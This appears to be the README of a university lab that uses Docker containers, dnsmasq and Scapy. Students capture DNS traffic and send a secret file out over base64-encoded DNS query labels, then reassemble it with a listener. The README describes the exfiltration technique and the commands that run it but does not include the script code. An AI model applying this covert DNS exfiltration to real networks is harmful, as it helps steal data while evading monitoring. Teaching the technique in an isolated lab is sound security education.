# DNS Exfiltration Lab

Dockerized lab for experimenting with DNS basics and covert data exfiltration over DNS. You build a dnsmasq resolver, send crafted DNS queries with Scapy from a client, capture traffic, and reconstruct a secret transmitted via DNS.

## Repo contents
- `docker-compose.yml` – two-node lab network with fixed IPs (`dns` at `172.28.10.2`, `client` at `172.28.10.12`).
- `Dockerfile.dns` – dnsmasq + tcpdump + Python/Scapy host.
- `Dockerfile.client` – Scapy-enabled client that generates DNS queries.
- `dnsmasq.conf` – resolver config bound to `127.0.0.1` and `172.28.10.2`, forwards to 1.1.1.1/8.8.8.8, logs to `/var/log/dnsmasq.log`.
- `exfiltrate.py` – base64-url encodes `/secret.txt`, chunks it, and sends chunks as DNS queries with ascending TxIDs.
- `listener.py` – sniffs UDP/53, extracts chunks from queried labels, orders by TxID, decodes base64, and writes `/secret.txt`.
- `basic-dns.pcap` / `exfil-dns.pcap` – example captures for Tasks 1 and 2.
- `secret.txt` – sample payload to exfiltrate.

## Prerequisites
- Docker and docker-compose.
- Make sure UDP/53 on the host is available (compose publishes `dns` port 53).

## Build and start the lab
```bash
docker compose build
docker compose up -d
```
Both containers idle with `tail -f /dev/null` so you can run commands manually.

## Task 1: dnsmasq + basic DNS capture
1) In the `dns` container, start dnsmasq and a capture:
```bash
docker exec -it dns sh -c "dnsmasq -d"            # in one terminal
docker exec -it dns sh -c "tcpdump -i eth0 -w /basic-dns.pcap udp port 53"  # in another
```
2) From the `client`, query `cs.uic.edu` using the `dns` resolver:
```bash
docker exec -it client sh
nslookup cs.uic.edu 172.28.10.2    # or: dig @172.28.10.2 cs.uic.edu
```
3) Stop tcpdump when the query completes and copy the capture if needed:
```bash
docker cp dns:/basic-dns.pcap ./basic-dns.pcap
```
dnsmasq logs will be in `/var/log/dnsmasq.log`.

## Task 2: DNS exfiltration with Scapy
1) On `dns`, run the listener (sniffs UDP/53 for `*.doesnotexist.com`):
```bash
docker exec -it dns sh
python3 /listener.py
```
2) In another `dns` shell, capture traffic for grading:
```bash
tcpdump -i eth0 -w /exfil-dns.pcap udp port 53
```
3) On `client`, send the secret:
```bash
docker exec -it client sh
python3 /exfiltrate.py      # reads /secret.txt, sends chunks to 172.28.10.2
```
`listener.py` reassembles and writes `/secret.txt` in the DNS container. Stop tcpdump after transfer and `docker cp dns:/exfil-dns.pcap ./exfil-dns.pcap` if you need the file locally.

## Script notes
- `exfiltrate.py` env vars: `TARGET_DNS_IP` (default `172.28.10.2`), `BASE_DOMAIN` (`doesnotexist.com`), `CHUNK_SIZE` (base64 chars per query, default 50), `DELAY_SEC` (pacing between packets).
- TxIDs increment per chunk so `listener.py` can order packets; base64 is URL-safe and padding stripped for label safety.
- `listener.py` re-pads base64, sorts chunks by TxID, decodes as UTF-8 when possible, otherwise writes raw bytes.

## Cleanup
```bash
docker compose down
```
